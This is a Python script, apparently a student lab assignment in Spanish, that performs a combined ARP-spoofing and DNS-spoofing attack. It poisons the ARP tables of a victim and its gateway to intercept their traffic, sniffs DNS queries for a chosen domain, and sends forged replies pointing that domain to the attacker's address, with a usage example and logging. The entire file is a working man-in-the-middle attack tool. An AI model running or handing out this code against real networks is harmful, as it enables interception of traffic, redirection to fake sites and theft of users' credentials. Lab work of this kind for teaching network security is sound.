#!/usr/bin/env python3
"""
=============================================================================
  DNS SPOOFING — Envenenamiento de respuestas DNS
=============================================================================
  Autor      : Heldry Terrero
  Matricula  : 2025-0719
  Topología  : PNetLab - Red 20.25.7.0/24
  Atacante   : 20.25.7.100
  Víctima    : 20.25.7.10
  Gateway    : 20.25.7.1
  
  USO:
    sudo python3 dns_spoofing.py -d itla.edu.do -t 20.25.7.10 -g 20.25.7.1
=============================================================================
"""

import os
import sys
import time
import argparse
import threading
import socket

try:
    from scapy.all import (DNS, DNSQR, DNSRR, IP, UDP, Ether, ARP, 
                          send, sniff, conf, get_if_hwaddr, srp)
except ImportError:
    print("[!] Instalar: sudo apt install python3-scapy -y")
    sys.exit(1)

RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"; CYAN = "\033[96m"; RESET = "\033[0m"

conf.verb = 0

def enable_ip_forward(enable=True):
    """Habilita/deshabilita IP forwarding."""
    val = "1" if enable else "0"
    os.system(f"echo {val} > /proc/sys/net/ipv4/ip_forward")

def get_mac(ip, iface):
    """Obtiene MAC mediante ARP request con retry."""
    for attempt in range(3):
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), 
                         iface=iface, timeout=3, verbose=False)
            if ans:
                return ans[0][1].hwsrc
        except:
            pass
        time.sleep(1)
    return None

def arp_spoof(target_ip, gateway_ip, iface):
    """ARP spoofing para ser MITM."""
    print(f"\n{CYAN}[ARP Spoof] Obteniendo direcciones MAC...{RESET}")
    
    target_mac = get_mac(target_ip, iface)
    gateway_mac = get_mac(gateway_ip, iface)
    attacker_mac = get_if_hwaddr(iface)
    
    if not target_mac:
        print(f"{RED}[!] No se pudo obtener MAC de víctima {target_ip}{RESET}")
        return None
    if not gateway_mac:
        print(f"{RED}[!] No se pudo obtener MAC de gateway {gateway_ip}{RESET}")
        return None
    
    print(f"{GREEN}[+] Target:{RESET} {target_ip} -> {target_mac}")
    print(f"{GREEN}[+] Gateway:{RESET} {gateway_ip} -> {gateway_mac}")
    print(f"{GREEN}[+] Atacante:{RESET} {attacker_mac}\n")
    
    def spoof():
        while True:
            send(ARP(op=2, pdst=target_ip, psrc=gateway_ip, 
                    hwsrc=attacker_mac, hwdst=target_mac), 
                 iface=iface, verbose=False)
            send(ARP(op=2, pdst=gateway_ip, psrc=target_ip,
                    hwsrc=attacker_mac, hwdst=gateway_mac), 
                 iface=iface, verbose=False)
            time.sleep(2)
    
    thread = threading.Thread(target=spoof, daemon=True)
    thread.start()
    return (target_mac, gateway_mac)

def restore_arp(target_ip, gateway_ip, target_mac, gateway_mac, iface):
    """Restaura tablas ARP al salir."""
    print(f"\n{CYAN}[*] Restaurando tablas ARP...{RESET}")
    for _ in range(5):
        send(ARP(op=2, pdst=target_ip, psrc=gateway_ip, 
                hwsrc=gateway_mac, hwdst="ff:ff:ff:ff:ff:ff"), 
             iface=iface, verbose=False)
        send(ARP(op=2, pdst=gateway_ip, psrc=target_ip,
                hwsrc=target_mac, hwdst="ff:ff:ff:ff:ff:ff"), 
             iface=iface, verbose=False)
        time.sleep(0.5)
    print(f"{GREEN}[+] ARP restaurado{RESET}")

def dns_spoof_packet(pkt, target_domain, fake_ip, iface):
    """Procesa y responde paquetes DNS."""
    try:
        if not pkt.haslayer(DNS) or not pkt.haslayer(UDP):
            return
        
        if pkt[DNS].qr != 0:
            return
        
        qname = pkt[DNS].qd.qname
        if isinstance(qname, bytes):
            queried = qname.decode('utf-8', errors='ignore').rstrip('.').lower()
        else:
            queried = str(qname).rstrip('.').lower()
        
        if target_domain.lower() not in queried:
            return
        
        print(f"\n{YELLOW}[DNS Query]{RESET} {queried} desde {pkt[IP].src}")
        
        dns_resp = DNS(
            id=pkt[DNS].id,
            qr=1,
            aa=1,
            ra=1,
            opcode=0,
            qdcount=1,
            ancount=1,
            nscount=0,
            arcount=0,
            qd=DNSQR(qname=qname, qtype='A', qclass='IN'),
            an=DNSRR(
                rrname=qname,
                type='A',
                rclass='IN',
                ttl=300,
                rdata=fake_ip
            )
        )
        
        response = IP(src=pkt[IP].dst, dst=pkt[IP].src) / \
                   UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) / \
                   dns_resp
        
        send(response, iface=iface, verbose=False)
        print(f"{GREEN}[DNS Spoof]{RESET} {queried} -> {fake_ip}")
        
        with open("/tmp/dns_spoof.log", "a") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} | {pkt[IP].src} | {queried} -> {fake_ip}\n")
        
    except Exception as e:
        pass

def main():
    print(f"{RED}\n=== DNS SPOOFING - Heldry Terrero (2025-0719) ==={RESET}")
    print(f"{CYAN}Red: 20.25.7.0/24 | Atacante: 20.25.7.100{RESET}\n")
    
    if os.geteuid() != 0:
        print(f"{RED}[!] Ejecutar como root: sudo python3 {sys.argv[0]}{RESET}")
        sys.exit(1)
    
    parser = argparse.ArgumentParser(
        description="DNS Spoofing - Heldry Terrero 2025-0719",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
EJEMPLO:
  sudo python3 dns_spoofing.py -d itla.edu.do -t 20.25.7.10 -g 20.25.7.1
        """
    )
    parser.add_argument("-i", "--interface", default="eth0", help="Interfaz (default: eth0)")
    parser.add_argument("-d", "--domain", required=True, help="Dominio a spoofear")
    parser.add_argument("-f", "--fake-ip", default="20.25.7.100", help="IP falsa (default: 20.25.7.100)")
    parser.add_argument("-t", "--target", required=True, help="IP víctima")
    parser.add_argument("-g", "--gateway", required=True, help="IP gateway/router")
    
    args = parser.parse_args()
    
    print(f"{CYAN}=== CONFIGURACIÓN ==={RESET}")
    print(f"Dominio: {args.domain}")
    print(f"Fake IP: {args.fake_ip}")
    print(f"Víctima: {args.target}")
    print(f"Gateway: {args.gateway}")
    print(f"Interfaz: {args.interface}\n")
    
    print(f"{YELLOW}[*] Verificando servidor web...{RESET}")
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        result = sock.connect_ex((args.fake_ip, 80))
        if result == 0:
            print(f"{GREEN}[+] Servidor web activo en {args.fake_ip}:80{RESET}\n")
        else:
            print(f"{YELLOW}[!] No hay servidor web. Inicia: sudo systemctl start apache2{RESET}\n")
    except:
        pass
    finally:
        sock.close()
    
    enable_ip_forward(True)
    
    macs = arp_spoof(args.target, args.gateway, args.interface)
    if not macs:
        enable_ip_forward(False)
        sys.exit(1)
    
    target_mac, gateway_mac = macs
    
    print(f"{GREEN}[+] ARP Spoofing activo - Eres MITM{RESET}")
    print(f"{YELLOW}[*] Esperando consultas DNS... (Ctrl+C para detener){RESET}\n")
    
    bpf_filter = f"udp port 53 and (host {args.target} or host {args.gateway})"
    
    try:
        sniff(
            iface=args.interface,
            filter=bpf_filter,
            prn=lambda pkt: dns_spoof_packet(pkt, args.domain, args.fake_ip, args.interface),
            store=False
        )
    except KeyboardInterrupt:
        pass
    finally:
        enable_ip_forward(False)
        restore_arp(args.target, args.gateway, target_mac, gateway_mac, args.interface)
        print(f"\n{GREEN}[+] Finalizado. Log: /tmp/dns_spoof.log{RESET}")

if __name__ == "__main__":
    main()